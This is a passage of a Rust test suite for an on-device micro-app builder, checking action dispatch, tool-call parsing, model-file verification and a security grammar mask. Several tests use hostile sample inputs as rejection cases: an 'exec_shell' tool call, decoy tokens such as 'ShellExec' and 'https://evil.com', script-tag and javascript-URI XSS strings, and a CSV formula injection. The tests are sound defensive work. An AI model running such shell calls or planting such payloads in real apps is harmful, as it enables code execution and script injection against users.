        assert_eq!(r2.rendered_state.record_counts["habits"], 2);
        // Live SearchBar filter returns only the matching record!
        assert_eq!(r2.rendered_state.collections["habits"].len(), 1);
        assert_eq!(
            r2.rendered_state.collections["habits"][0]["label"],
            "Morning Meditation"
        );

        // 3. Guardrail rejects negative count BEFORE mutating data.enc.
        let mut bad_inputs = BTreeMap::new();
        bad_inputs.insert("label".into(), json!("Bad"));
        bad_inputs.insert("count".into(), json!(-10));
        assert!(execute_action(
            &vault,
            &bundle,
            &ActionDispatchRequest {
                action_id: "append_entry".into(),
                inputs: bad_inputs,
                search_query: None,
                active_tab: None,
            },
        )
        .is_err());
        assert_eq!(
            vault.load_data(&bundle.id).unwrap().records["habits"].len(),
            2
        );

        // 4. ToggleRecordField flips checked false -> true on record 2.
        let rec2_id = vault.load_data(&bundle.id).unwrap().records["habits"][1]["id"]
            .as_str()
            .unwrap()
            .to_string();
        let mut tog = BTreeMap::new();
        tog.insert("id".into(), json!(rec2_id));
        let r_tog = execute_action(
            &vault,
            &bundle,
            &ActionDispatchRequest {
                action_id: "toggle_item".into(),
                inputs: tog,
                search_query: None,
                active_tab: None,
            },
        )
        .expect("toggle item");
        assert_eq!(
            r_tog.rendered_state.collections["habits"][1]["checked"],
            true
        );
        assert_eq!(r_tog.rendered_state.metrics["habit_streak"], "2");

        // 5. IncrementField bumps count by delta (+1.0).
        let mut inc = BTreeMap::new();
        inc.insert("id".into(), json!(rec1_id));
        let r_inc = execute_action(
            &vault,
            &bundle,
            &ActionDispatchRequest {
                action_id: "bump_count".into(),
                inputs: inc,
                search_query: None,
                active_tab: None,
            },
        )
        .expect("increment count");
        assert_eq!(r_inc.rendered_state.collections["habits"][0]["count"], 2.0);

        // 6. UpdateRecord updates label cleanly.
        let mut upd = BTreeMap::new();
        upd.insert("id".into(), json!(rec1_id));
        upd.insert("label".into(), json!("Deep Breathing"));
        let r_upd = execute_action(
            &vault,
            &bundle,
            &ActionDispatchRequest {
                action_id: "update_habit".into(),
                inputs: upd,
                search_query: None,
                active_tab: None,
            },
        )
        .expect("update habit");
        assert_eq!(
            r_upd.rendered_state.collections["habits"][0]["label"],
            "Deep Breathing"
        );

        // 7. SetStateValue + ComputeSummary + SpeakText interpolation.
        let mut st_in = BTreeMap::new();
        st_in.insert("focus".into(), json!("Calm Energy"));
        let _ = execute_action(
            &vault,
            &bundle,
            &ActionDispatchRequest {
                action_id: "set_focus".into(),
                inputs: st_in,
                search_query: None,
                active_tab: None,
            },
        )
        .expect("set state");
        let r_sum = execute_action(
            &vault,
            &bundle,
            &ActionDispatchRequest {
                action_id: "compute_goal_pct".into(),
                inputs: BTreeMap::new(),
                search_query: None,
                active_tab: None,
            },
        )
        .expect("compute goal pct");
        assert!(r_sum.rendered_state.metrics.contains_key("goal_pct"));
        let r_speak = execute_action(
            &vault,
            &bundle,
            &ActionDispatchRequest {
                action_id: "speak_status".into(),
                inputs: BTreeMap::new(),
                search_query: None,
                active_tab: None,
            },
        )
        .expect("speak status");
        assert_eq!(
            r_speak.spoken_reply.as_deref(),
            Some("Streak is 2 and focus is Calm Energy.")
        );

        // 8. ExportLocalFile writes strictly inside <vault_dir>/exports/<app_id>/ with CSV sanitization.
        let r_csv = execute_action(
            &vault,
            &bundle,
            &ActionDispatchRequest {
                action_id: "export_csv".into(),
                inputs: BTreeMap::new(),
                search_query: None,
                active_tab: None,
            },
        )
        .expect("export csv");
        let csv_path = PathBuf::from(r_csv.export_path.expect("csv path"));
        assert!(csv_path.starts_with(tmp.path().join("exports").join(&bundle.id)));
        let csv_text = fs::read_to_string(&csv_path).expect("read csv");
        assert!(csv_text.contains("'=SUM(A1:A2) Evening Walk"));

        let r_json = execute_action(
            &vault,
            &bundle,
            &ActionDispatchRequest {
                action_id: "export_json".into(),
                inputs: BTreeMap::new(),
                search_query: None,
                active_tab: None,
            },
        )
        .expect("export json");
        let json_path = PathBuf::from(r_json.export_path.expect("json path"));
        let exported_rows: Value =
            serde_json::from_str(&fs::read_to_string(&json_path).unwrap()).unwrap();
        assert_eq!(exported_rows.as_array().unwrap().len(), 2);

        // 9. DeleteRecord removes record 1 cleanly.
        let mut del = BTreeMap::new();
        del.insert("id".into(), json!(rec1_id));
        let r_del = execute_action(
            &vault,
            &bundle,
            &ActionDispatchRequest {
                action_id: "delete_entry".into(),
                inputs: del,
                search_query: None,
                active_tab: None,
            },
        )
        .expect("delete record");
        assert_eq!(r_del.rendered_state.record_counts["habits"], 1);
    }

    #[test]
    fn functiongemma_native_escape_syntax_and_json_parser_edge_cases() {
        // 1. Standard FunctionGemma `<escape>...<escape>` syntax.
        let fg1 = "<start_function_call>call:create_micro_app{prompt:<escape>Become a private migraine tracker<escape>,suggested_id:<escape>migraine_tracker<escape>}<end_function_call>";
        let cmd1 = parse_functiongemma_tool_call(fg1, "Become a private migraine tracker")
            .expect("parse native FunctionGemma call");
        assert_eq!(cmd1.tool, MobileToolName::CreateMicroApp);
        assert_eq!(
            cmd1.arguments["prompt"],
            "Become a private migraine tracker"
        );
        assert_eq!(cmd1.arguments["suggested_id"], "migraine_tracker");
        assert_eq!(cmd1.routed_by, TIER1_ROUTER_MODEL_ID);

        // 2. XML-style `<escape>...</escape>` closing tag tolerance + nested object & primitives.
        let fg2 = "<start_function_call>call:run_micro_app_action{app_id:<escape>migraine_tracker</escape>,action_id:<escape>append_entry</escape>,payload:{severity:7,trigger:<escape>Stress</escape>,dose_taken:true}}<end_function_call>";
        let cmd2 = parse_functiongemma_tool_call(fg2, "Log severity 7 stress")
            .expect("parse nested payload");
        assert_eq!(cmd2.tool, MobileToolName::RunMicroAppAction);
        assert_eq!(cmd2.arguments["app_id"], "migraine_tracker");
        assert_eq!(cmd2.arguments["payload"]["severity"], 7);
        assert_eq!(cmd2.arguments["payload"]["trigger"], "Stress");
        assert_eq!(cmd2.arguments["payload"]["dose_taken"], true);

        // 3. Empty argument call.
        let fg3 = "<start_function_call>call:check_privacy_ledger{}<end_function_call>";
        let cmd3 = parse_functiongemma_tool_call(fg3, "Check privacy").expect("empty call");
        assert_eq!(cmd3.tool, MobileToolName::CheckPrivacyLedger);
        assert_eq!(cmd3.arguments, json!({}));

        // 4. Reject unknown tool name and unclosed escape cleanly.
        assert!(parse_functiongemma_tool_call(
            "<start_function_call>call:exec_shell{cmd:<escape>id<escape>}<end_function_call>",
            "bad"
        )
        .is_err());
        assert!(parse_functiongemma_tool_call(
            "<start_function_call>call:create_micro_app{prompt:<escape>unclosed}<end_function_call>",
            "bad"
        )
        .is_err());
    }

    #[test]
    fn c_abi_load_models_voice_command_and_dispatch_action_roundtrip() {
        let tmp_vault = TestTempDir::new("ffi_phase4a_vault");
        let tmp_models = TestTempDir::new("ffi_phase4a_models");
        let vault_c = CString::new(tmp_vault.path().to_str().unwrap()).unwrap();
        let models_c = CString::new(tmp_models.path().to_str().unwrap()).unwrap();
        let key = [0x3Cu8; 32];

        let handle = unsafe { ffi::sw_mobile_init(vault_c.as_ptr(), key.as_ptr(), 32, 0) };
        assert!(!handle.is_null());

        // 1. sw_mobile_load_models on empty dir succeeds honestly with 0 loaded models & warnings.
        let load_empty =
            take_c_json(unsafe { ffi::sw_mobile_load_models(handle, models_c.as_ptr()) });
        assert_eq!(load_empty["ok"], true);
        assert_eq!(load_empty["report"]["router_loaded"], false);
        assert_eq!(load_empty["report"]["builder_available"], false);

        // Tampered GGUF in models dir is rejected by SHA-256 verification!
        fs::write(tmp_models.path().join(ROUTER_GGUF_FILENAME), b"tampered").unwrap();
        let load_tampered =
            take_c_json(unsafe { ffi::sw_mobile_load_models(handle, models_c.as_ptr()) });
        assert_eq!(load_tampered["ok"], false);
        let _ = fs::remove_file(tmp_models.path().join(ROUTER_GGUF_FILENAME));

        // 2. Turn 1: sw_mobile_voice_command creates migraine tracker (honest deterministic_fallback).
        unsafe extern "C" fn count_tokens(chunk: *const c_char, user_data: *mut c_void) {
            if !chunk.is_null() && !user_data.is_null() {
                *user_data.cast::<usize>() += 1;
            }
        }
        let mut streamed_count: usize = 0;
        let t1_c = CString::new(
            "Become a private migraine tracker with pain slider 1 to 10, trigger picker, and a 7-day trend chart",
        )
        .unwrap();
        let t1 = take_c_json(unsafe {
            ffi::sw_mobile_voice_command(
                handle,
                t1_c.as_ptr(),
                ptr::null(),
                Some(count_tokens),
                (&mut streamed_count as *mut usize).cast::<c_void>(),
            )
        });
        assert_eq!(t1["ok"], true);
        assert_eq!(t1["tool"], "create_micro_app");
        // Rule 3 honesty: never claim "neural_live" when GGUF weights are not loaded!
        assert_eq!(t1["inference_mode"], "deterministic_fallback");
        assert!(streamed_count > 0);
        let app_id = t1["bundle"]["id"].as_str().unwrap().to_string();
        assert_eq!(t1["bundle"]["version"], 1);
        assert!(t1["rendered_state"]["metrics"].is_object());

        // 3. Turn 2: sw_mobile_dispatch_action logs a migraine entry & verifies ciphertext + metrics.
        let app_id_c = CString::new(app_id.as_str()).unwrap();
        let payload_c = CString::new(
            json!({
                "action_id": "append_entry",
                "inputs": {
                    "date": "2026-12-03",
                    "severity": 8,
                    "trigger": "Light",
                    "medication": "Magnesium 400mg",
                    "symptom": "Aura headache"
                }
            })
            .to_string(),
        )
        .unwrap();
        let disp = take_c_json(unsafe {
            ffi::sw_mobile_dispatch_action(handle, app_id_c.as_ptr(), payload_c.as_ptr())
        });
        assert_eq!(disp["ok"], true);
        assert_eq!(disp["rendered_state"]["metrics"]["avg_severity"], "8");
        assert_eq!(disp["rendered_state"]["record_counts"]["daily_logs"], 1);
        assert!(disp["spoken_reply"].as_str().unwrap().contains('8'));

        // sw_mobile_get_micro_app_json includes additive rendered_state.
        let fetched =
            take_c_json(unsafe { ffi::sw_mobile_get_micro_app_json(handle, app_id_c.as_ptr()) });
        assert_eq!(fetched["ok"], true);
        assert_eq!(fetched["rendered_state"]["metrics"]["avg_severity"], "8");

        // 4. Turn 3: Voice morph edit -> v2 dark violet + medication checklist, records preserved!
        let t3_c =
            CString::new("Add a medication checklist and switch the theme to dark violet").unwrap();
        let t3 = take_c_json(unsafe {
            ffi::sw_mobile_voice_command(
                handle,
                t3_c.as_ptr(),
                app_id_c.as_ptr(),
                None,
                ptr::null_mut(),
            )
        });
        assert_eq!(t3["ok"], true);
        assert_eq!(t3["tool"], "edit_micro_app");
        assert_eq!(t3["bundle"]["version"], 2);
        assert_eq!(t3["bundle"]["accent_hex"], "#7C3AED");
        assert_eq!(t3["rendered_state"]["record_counts"]["daily_logs"], 1);

        // 5. Null-pointer safety on all 3 new C-ABI endpoints.
        assert_eq!(
            take_c_json(unsafe { ffi::sw_mobile_load_models(ptr::null_mut(), ptr::null()) })["ok"],
            false
        );
        assert_eq!(
            take_c_json(unsafe {
                ffi::sw_mobile_voice_command(
                    ptr::null_mut(),
                    ptr::null(),
                    ptr::null(),
                    None,
                    ptr::null_mut(),
                )
            })["ok"],
            false
        );
        assert_eq!(
            take_c_json(unsafe {
                ffi::sw_mobile_dispatch_action(ptr::null_mut(), ptr::null(), ptr::null())
            })["ok"],
            false
        );

        unsafe {
            ffi::sw_mobile_destroy(handle);
        }
    }

    #[test]
    fn neural_runtime_residency_symlink_rejection_and_os_lifecycle_hooks() {
        let tmp = TestTempDir::new("neural_lifecycle");
        let mut ledger = PrivacyLedger::default();
        let mut rt = MobileNeuralRuntime::with_isolated_gpu_guard(PrivacyMode::SovereignDeviceOnly);

        // 1. 4 GB device selects SingleResidentSwap; 8 GB device selects DualResident.
        let dev_4gb = MobileDeviceProfile {
            platform: MobilePlatform::Android,
            total_ram_mb: 4_096,
            available_ram_mb: 1_400,
            ram_measured: true,
            performance_cores: 2,
            efficiency_cores: 6,
            has_metal: false,
            has_vulkan: true,
            thermal_state: ThermalState::Nominal,
            thermal_measured: true,
            low_power_mode: false,
            low_power_measured: true,
            privacy_mode: PrivacyMode::SovereignDeviceOnly,
        };
        let rep_4 = rt
            .load_models_from_dir(tmp.path(), &mut ledger, &dev_4gb)
            .expect("empty dir load 4gb");
        assert_eq!(rep_4.residency_policy, ResidencyPolicy::SingleResidentSwap);

        let dev_8gb = MobileDeviceProfile {
            total_ram_mb: 8_192,
            available_ram_mb: 4_500,
            has_metal: true,
            ..dev_4gb
        };
        let rep_8 = rt
            .load_models_from_dir(tmp.path(), &mut ledger, &dev_8gb)
            .expect("empty dir load 8gb");
        assert_eq!(rep_8.residency_policy, ResidencyPolicy::DualResident);

        // 2. Symlinked GGUF artifact MUST be rejected by verify_model_file / load_models_from_dir.
        #[cfg(unix)]
        {
            let real_target = tmp.path().join("other.bin");
            fs::write(&real_target, b"dummy").unwrap();
            let link_path = tmp.path().join(ROUTER_GGUF_FILENAME);
            std::os::unix::fs::symlink(&real_target, &link_path).unwrap();
            let err = rt
                .load_models_from_dir(tmp.path(), &mut ledger, &dev_8gb)
                .expect_err("symlinked GGUF must be rejected");
            assert!(matches!(
                err,
                NeuralError::Privacy(PrivacyError::ArtifactReadError { .. })
            ));
            let _ = fs::remove_file(&link_path);
        }

        // 3. Real OS lifecycle hooks wire directly into `MetalLifecycleGuard`.
        let bg = rt.on_background();
        assert!(bg.gpu_backgrounded);
        assert!(rt.is_backgrounded());

        // Routing while backgrounded honestly reports DeterministicFallback with background reason.
        let route_bg = rt
            .route_voice_with_functiongemma("Build a note app", None, &[])
            .expect("fallback route while backgrounded");
        assert_eq!(
            route_bg.telemetry.inference_mode,
            InferenceMode::DeterministicFallback
        );
        assert!(route_bg
            .telemetry
            .fallback_reason
            .as_deref()
            .unwrap_or("")
            .contains("background"));

        let mem = rt.on_memory_warning();
        assert!(!mem.builder_evicted);

        let fg = rt.on_foreground();
        assert!(!fg.gpu_backgrounded);
        assert!(!rt.is_backgrounded());
    }

    #[test]
    fn deterministic_starter_domains_and_theme_morph_coverage() {
        let prompts = [
            "Become a private migraine tracker with pain slider 1 to 10",
            "Build a private expense budget splitter",
            "Create a 16:8 intermittent fasting timer",
            "Make a daily habit checklist coach",
            "Build a workout and protein macro tracker",
            "Create a private mood journal and flashcards app",
            "Build a custom garden watering tracker with slider and progress bar in emerald",
        ];
        for p in prompts {
            let v1 = synthesize_micro_app(p, None, TIER2_BUILDER_MODEL_ID);
            validate_micro_app_bundle(&v1, PrivacyMode::SovereignDeviceOnly)
                .unwrap_or_else(|e| panic!("prompt '{p}' produced invalid bundle: {e}"));
            let v2 = synthesize_micro_app(
                "Add a medication checklist and switch the theme to dark crimson",
                Some(&v1),
                TIER2_BUILDER_MODEL_ID,
            );
            assert_eq!(v2.id, v1.id);
            assert_eq!(v2.version, 2);
            assert_eq!(v2.accent_hex.as_deref(), Some("#DC2626"));
            validate_micro_app_bundle(&v2, PrivacyMode::SovereignDeviceOnly)
                .unwrap_or_else(|e| panic!("edit on '{p}' produced invalid bundle: {e}"));
        }
    }

    fn build_test_grammar_vocab(
        extra_tokens: &[&str],
    ) -> (
        std::sync::Arc<MicroAppGrammarVocab>,
        std::collections::HashMap<String, usize>,
        usize,
    ) {
        let mut pieces: Vec<Vec<u8>> = Vec::new();
        let mut index = std::collections::HashMap::new();

        let mut push_tok = |s: &str| -> usize {
            if let Some(&existing) = index.get(s) {
                return existing;
            }
            let id = pieces.len();
            pieces.push(s.as_bytes().to_vec());
            index.insert(s.to_string(), id);
            id
        };

        // Single printable ASCII characters so every valid prefix/JSON syntax token exists.
        for b in 0x20u8..=0x7Eu8 {
            let s = String::from(b as char);
            push_tok(&s);
        }
        for &w in ALLOWED_UI_NODE_TYPES {
            push_tok(w);
        }
        for &a in ALLOWED_SWL_ACTION_TYPES {
            push_tok(a);
        }
        for &t in ALLOWED_SWL_TRIGGER_TYPES {
            push_tok(t);
        }
        for &g in ALLOWED_GUARDRAIL_CHECK_TYPES {
            push_tok(g);
        }
        for &op in ALLOWED_SUMMARY_OPS {
            push_tok(op);
        }
        for &fmt in ALLOWED_EXPORT_FORMATS {
            push_tok(fmt);
        }
        for &tok in extra_tokens {
            push_tok(tok);
        }

        let eog_id = pieces.len();
        pieces.push(b"<|im_end|>".to_vec());
        index.insert("<|im_end|>".to_string(), eog_id);

        let vocab = std::sync::Arc::new(MicroAppGrammarVocab::from_pieces(
            pieces,
            vec![eog_id as u32],
            vec![],
        ));
        (vocab, index, eog_id)
    }

    #[test]
    fn grammar_mask_enforces_valid_27_widgets_9_actions_3_triggers_and_hex_accent() {
        assert_eq!(ALLOWED_UI_NODE_TYPES.len(), 27);
        assert_eq!(ALLOWED_SWL_ACTION_TYPES.len(), 9);
        assert_eq!(ALLOWED_SWL_TRIGGER_TYPES.len(), 3);
        assert_eq!(ALLOWED_GUARDRAIL_CHECK_TYPES.len(), 7);

        let decoys = [
            "OpenPicker",
            "WebView",
            "ShellExec",
            "CronJob",
            "AllowHttp",
            "Button\"",
            "#7C3AED",
            "#0284C7",
            "#00ff99",
            "violet",
            "#GGG000",
            "#12345\"",
            "#1234567",
            "Input",
            "Box",
            "null",
        ];
        let (vocab, idx, _eog) = build_test_grammar_vocab(&decoys);
        let vocab_len = vocab.vocab_size();

        // 1. All 27 UiNode variants allowed inside ui_tree, children, item_template, and TabGroup.content;
        //    invalid widget names like WebView / OpenPicker are masked to -inf.
        for prefix in [
            r#"{"ui_tree":{"type":""#,
            r#"{"ui_tree":{"type":"VStack","children":[{"type":""#,
            r#"{"ui_tree":{"type":"List","item_template":{"type":""#,
            r#"{"ui_tree":{"type":"TabGroup","tabs":[{"id":"t1","title":"Main","content":{"type":""#,
        ] {
            let mut mask = MicroAppGrammarMask::new(std::sync::Arc::clone(&vocab));
            assert!(
                mask.advance_bytes(prefix.as_bytes()),
                "prefix must advance cleanly: {prefix}"
            );
            let mut logits = vec![1.0f32; vocab_len];
            mask.mask_logits_for_current_state(&mut logits);
            for &widget in ALLOWED_UI_NODE_TYPES {
                assert!(
                    logits[idx[widget]].is_finite(),
                    "UiNode variant '{widget}' must stay allowed under {prefix}"
                );
            }
            for invalid in ["OpenPicker", "WebView", "ShellExec", "CronJob"] {
                assert_eq!(
                    logits[idx[invalid]],
                    f32::NEG_INFINITY,
                    "invalid UiNode '{invalid}' must be masked under {prefix}"
                );
            }
        }

        // Verify prefix-pair disambiguation: after "Text", BOTH `"` (Text) and `Input` (TextInput)
        // remain allowed while `Box` is masked.
        {
            let mut mask = MicroAppGrammarMask::new(std::sync::Arc::clone(&vocab));
            assert!(mask.advance_bytes(br#"{"ui_tree":{"type":"Text"#));
            let mut logits = vec![1.0f32; vocab_len];
            mask.mask_logits_for_current_state(&mut logits);
            assert!(
                logits[idx["\""]].is_finite(),
                "exact 'Text' must allow closing quote"
            );
            assert!(
                logits[idx["Input"]].is_finite(),
                "'TextInput' continuation must be allowed"
            );
            assert_eq!(logits[idx["Box"]], f32::NEG_INFINITY);
        }

        // 2. All 9 SwlAction variants allowed inside swl_workflow.actions; unknown actions blocked.
        {
            let mut mask = MicroAppGrammarMask::new(std::sync::Arc::clone(&vocab));
            assert!(mask.advance_bytes(br#"{"swl_workflow":{"actions":[{"type":""#));
            let mut logits = vec![1.0f32; vocab_len];
            mask.mask_logits_for_current_state(&mut logits);
            for &act in ALLOWED_SWL_ACTION_TYPES {
                assert!(
                    logits[idx[act]].is_finite(),
                    "SwlAction variant '{act}' must stay allowed"
                );
            }
            for invalid in ["OpenPicker", "VStack", "ButtonTap", "ShellExec"] {
                assert_eq!(
                    logits[idx[invalid]],
                    f32::NEG_INFINITY,
                    "invalid SwlAction '{invalid}' must be masked"
                );
            }
        }

        // 3. All 3 SwlTrigger variants allowed inside swl_workflow.triggers; unknown triggers blocked.
        {
            let mut mask = MicroAppGrammarMask::new(std::sync::Arc::clone(&vocab));
            assert!(mask.advance_bytes(br#"{"swl_workflow":{"triggers":[{"type":""#));
            let mut logits = vec![1.0f32; vocab_len];
            mask.mask_logits_for_current_state(&mut logits);
            for &trig in ALLOWED_SWL_TRIGGER_TYPES {
                assert!(
                    logits[idx[trig]].is_finite(),
                    "SwlTrigger variant '{trig}' must stay allowed"
                );
            }
            // "Button" is a valid BPE prefix of "ButtonTap", so "Button" continues
            // while prematurely closing "Button\"" and non-trigger variants are masked.
            assert!(logits[idx["Button"]].is_finite());
            for invalid in [
                "CronJob",
                "Button\"",
                "Slider",
                "AppendRecord",
                "OpenPicker",
            ] {
                assert_eq!(
                    logits[idx[invalid]],
                    f32::NEG_INFINITY,
                    "invalid SwlTrigger '{invalid}' must be masked"
                );
            }
        }

        // 4. All 7 GuardrailCheck variants allowed inside swl_workflow.guardrails[*].check.
        {
            let mut mask = MicroAppGrammarMask::new(std::sync::Arc::clone(&vocab));
            assert!(mask
                .advance_bytes(br#"{"swl_workflow":{"guardrails":[{"id":"g1","check":{"type":""#));
            let mut logits = vec![1.0f32; vocab_len];
            mask.mask_logits_for_current_state(&mut logits);
            for &chk in ALLOWED_GUARDRAIL_CHECK_TYPES {
                assert!(
                    logits[idx[chk]].is_finite(),
                    "GuardrailCheck variant '{chk}' must stay allowed"
                );
            }
            assert_eq!(logits[idx["AllowHttp"]], f32::NEG_INFINITY);
        }

        // 5. `accent_hex` enforces `#RRGGBB` (or `null`) at both root and ProgressBar.
        for prefix in [
            r#"{"accent_hex":""#,
            r#"{"ui_tree":{"type":"ProgressBar","accent_hex":""#,
        ] {
            let mut mask = MicroAppGrammarMask::new(std::sync::Arc::clone(&vocab));
            assert!(mask.advance_bytes(prefix.as_bytes()));
            let mut logits = vec![1.0f32; vocab_len];
            mask.mask_logits_for_current_state(&mut logits);
            for valid_hex in ["#7C3AED", "#0284C7", "#00ff99", "#"] {
                assert!(
                    logits[idx[valid_hex]].is_finite(),
                    "valid hex '{valid_hex}' must be allowed under {prefix}"
                );
            }
            for invalid_hex in ["violet", "#GGG000", "#12345\"", "#1234567"] {
                assert_eq!(
                    logits[idx[invalid_hex]],
                    f32::NEG_INFINITY,
                    "invalid hex '{invalid_hex}' must be masked under {prefix}"
                );
            }
        }
        // Also verify `accent_hex: null` is accepted cleanly.
        {
            let mut mask = MicroAppGrammarMask::new(std::sync::Arc::clone(&vocab));
            assert!(mask.advance_bytes(br#"{"accent_hex":"#));
            let mut logits = vec![1.0f32; vocab_len];
            mask.mask_logits_for_current_state(&mut logits);
            assert!(logits[idx["\""]].is_finite());
            assert!(logits[idx["null"]].is_finite());
            assert_eq!(logits[idx["0"]], f32::NEG_INFINITY);
        }
    }

    #[test]
    fn grammar_mask_blocks_unknown_action_open_picker_and_closes_on_root_json_end() {
        let extras = [
            "Sure! Here is",
            "```json",
            "OpenPicker",
            "Open",
            "trailing prose",
            "<script>",
            "script",
            "javascript:",
            "https://evil.com",
        ];
        let (vocab, idx, eog_id) = build_test_grammar_vocab(&extras);
        let vocab_len = vocab.vocab_size();
        let mut mask = MicroAppGrammarMask::new(std::sync::Arc::clone(&vocab));

        // 1. Before root `{`: prose & markdown fences are blocked even with huge logits; `{` passes.
        let mut logits = vec![0.0f32; vocab_len];
        logits[idx["Sure! Here is"]] = 50.0;
        logits[idx["```json"]] = 45.0;
        logits[idx["{"]] = 1.0;
        mask.apply_logits(&mut logits, None);
        assert_eq!(logits[idx["Sure! Here is"]], f32::NEG_INFINITY);
        assert_eq!(logits[idx["```json"]], f32::NEG_INFINITY);
        assert_eq!(logits[idx["{"]], 1.0);
        assert_eq!(mask.stats().top1_overrides, 1);

        // 2. Inside swl_workflow.actions: `OpenPicker` / `Open` with logit +100.0 is blocked;
        //    valid `AppendRecord` survives and becomes argmax.
        assert!(mask.advance_bytes(
            br#"{"id":"migraine_tracker","description":"ok","swl_workflow":{"name":"wf","triggers":[],"actions":[{"type":""#
        ));
        let mut act_logits = vec![0.0f32; vocab_len];
        act_logits[idx["OpenPicker"]] = 100.0;
        act_logits[idx["Open"]] = 90.0;
        act_logits[idx["AppendRecord"]] = 2.0;
        mask.mask_logits_for_current_state(&mut act_logits);
        assert_eq!(act_logits[idx["OpenPicker"]], f32::NEG_INFINITY);
        assert_eq!(act_logits[idx["Open"]], f32::NEG_INFINITY);
        assert_eq!(act_logits[idx["AppendRecord"]], 2.0);
        assert!(mask.stats().enum_constrained_steps >= 1);
        assert!(mask.stats().top1_overrides >= 2);

        // 3. Complete `swl_workflow` all 4 keys -> `,` is blocked inside `swl_workflow` so
        //    `ui_tree` cannot be nested inside `swl_workflow`, forcing `}`!
        assert!(mask.advance_bytes(
            br#"AppendRecord","id":"append_entry","collection":"logs","fields":["pain"]}],"guardrails":[]"#
        ));
        let mut close_wf_logits = vec![1.0f32; vocab_len];
        mask.mask_logits_for_current_state(&mut close_wf_logits);
        assert_eq!(close_wf_logits[idx[","]], f32::NEG_INFINITY);
        assert!(close_wf_logits[idx["}"]].is_finite());

        // 4. Inside a free string, both single-token and cross-token `<script` / `javascript:` /
        //    `https://` payloads are masked out.
        assert!(mask.advance_bytes(br#"},"ui_tree":{"type":"Text","id":"t1","content":"hello <"#));
        let mut sec_logits = vec![1.0f32; vocab_len];
        mask.mask_logits_for_current_state(&mut sec_logits);
        assert_eq!(sec_logits[idx["<script>"]], f32::NEG_INFINITY);
        assert_eq!(sec_logits[idx["script"]], f32::NEG_INFINITY);
        assert_eq!(sec_logits[idx["javascript:"]], f32::NEG_INFINITY);
        assert_eq!(sec_logits[idx["https://evil.com"]], f32::NEG_INFINITY);

        // 5. Close root JSON object -> `is_root_closed()` becomes true and ONLY EOG stays finite!
        assert!(mask.advance_bytes(br#""}}"#));
        assert!(mask.is_root_closed());
        let mut eos_logits = vec![1.0f32; vocab_len];
        eos_logits[idx["trailing prose"]] = 80.0;
        eos_logits[idx["{"]] = 40.0;
        eos_logits[eog_id] = 0.5;
        mask.mask_logits_for_current_state(&mut eos_logits);
        assert_eq!(eos_logits[eog_id], 0.5);
        for (i, &val) in eos_logits.iter().enumerate() {
            if i != eog_id {
                assert_eq!(
                    val,
                    f32::NEG_INFINITY,
                    "non-EOG token {i} must be masked after root close"
                );
            }
        }

        // 6. Safety fail-open guard: when no allowed token has a finite logit, leave logits
        //    untouched instead of producing all -inf / NaN.
        let mut fail_open_logits = vec![1.0f32; vocab_len];
        fail_open_logits[eog_id] = f32::NEG_INFINITY;
        mask.mask_logits_for_current_state(&mut fail_open_logits);
        assert_eq!(fail_open_logits[idx["trailing prose"]], 1.0);
        assert_eq!(mask.stats().fail_open_steps, 1);
    }

    #[test]
    fn normalizer_fixes_benign_defaults_without_bypassing_security_guardrails() {
        // 1. Benign raw LFM3 output missing defaults, Air-Gap guardrails, duplicated node IDs,
        //    out-of-range Slider value, and undeclared benign local action references.
        let raw_benign = json!({
            "id": "My Migraine Tracker!",
            "title": "Migraine Tracker",
            "swl_workflow": {
                "name": "migraine_wf",
                "triggers": [
                    {"type": "ButtonTap", "button_id": "btn_save", "action_id": "save_pain"}
                ],
                "actions": [],
                "guardrails": []
            },
            "ui_tree": {
                "type": "VStack",
                "id": "root",
                "children": [
                    {
                        "type": "Form",
                        "id": "f_log",
                        "title": "Log Pain",
                        "submit_action_id": "save_pain",
                        "children": [
                            {
                                "type": "Slider",
                                "id": "s_pain",
                                "label": "Pain",
                                "field": "pain_level",
                                "min": 1.0,
                                "max": 10.0,
                                "step": 1.0,
                                "value": 0.0
                            },
                            {
                                "type": "Button",
                                "id": "btn_save",
                                "label": "Save",
                                "action_id": "save_pain"
                            },
                            {
                                "type": "VoicePromptButton",
                                "id": "btn_save",
                                "label": "Speak",
                                "action_id": "speak_summary"
                            }
                        ]
                    },
                    {
                        "type": "Checklist",
                        "id": "chk_meds",
                        "title": "Medications",
                        "collection": "meds",
                        "label_field": "name",
                        "checked_field": "taken",
                        "toggle_action_id": "toggle_med"
                    }
                ]
            }
        });

        let normalized = normalize_lfm3_bundle_json(&raw_benign, TIER2_BUILDER_MODEL_ID, None);
        let bundle: MicroAppBundle =
            serde_json::from_value(normalized).expect("normalized benign JSON must decode");
        validate_micro_app_bundle(&bundle, PrivacyMode::SovereignDeviceOnly)
            .expect("normalized benign bundle must pass strict validation");
        assert_eq!(bundle.id, "my_migraine_tracker");
        assert_eq!(bundle.version, 1);
        assert_eq!(bundle.created_by_model, TIER2_BUILDER_MODEL_ID);
        assert_eq!(bundle.kv_precision, MOBILE_KV_PRECISION);
        assert!(bundle
            .swl_workflow
            .guardrails
            .iter()
            .any(|g| matches!(g.check, GuardrailCheck::ForbidNetworkEgress)));
        assert!(bundle
            .swl_workflow
            .guardrails
            .iter()
            .any(|g| matches!(g.check, GuardrailCheck::RequireLocalStorageOnly)));
        assert!(bundle
            .swl_workflow
            .actions
            .iter()
            .any(|a| matches!(a, SwlAction::AppendRecord { id, .. } if id == "save_pain")));
        assert!(bundle
            .swl_workflow
            .actions
            .iter()
            .any(|a| matches!(a, SwlAction::ToggleRecordField { id, .. } if id == "toggle_med")));
        assert!(bundle
            .swl_workflow
            .actions
            .iter()
            .any(|a| matches!(a, SwlAction::SpeakText { id, .. } if id == "speak_summary")));

        // Edit normalization preserves existing.id and increments version to existing.version + 1.
        let edited_norm =
            normalize_lfm3_bundle_json(&raw_benign, TIER2_BUILDER_MODEL_ID, Some(&bundle));
        let edited: MicroAppBundle =
            serde_json::from_value(edited_norm).expect("edited bundle decodes");
        assert_eq!(edited.id, bundle.id);
        assert_eq!(edited.version, 2);
        validate_micro_app_bundle(&edited, PrivacyMode::SovereignDeviceOnly)
            .expect("edited bundle passes validation");

        // 2. Security violations MUST NEVER be stripped, softened, or bypassed!
        let valid_base = serde_json::to_value(&bundle).unwrap();
        let security_cases: Vec<(&str, Value)> = vec![
            ("script tag in title", {
                let mut v = valid_base.clone();
                v["title"] = json!("<script>alert(1)</script>");
                v
            }),
            ("javascript URI in description", {
                let mut v = valid_base.clone();
                v["description"] = json!("javascript:void(0)");
                v
            }),
            ("external URL in Text content", {
                let mut v = valid_base.clone();
                v["ui_tree"] = json!({
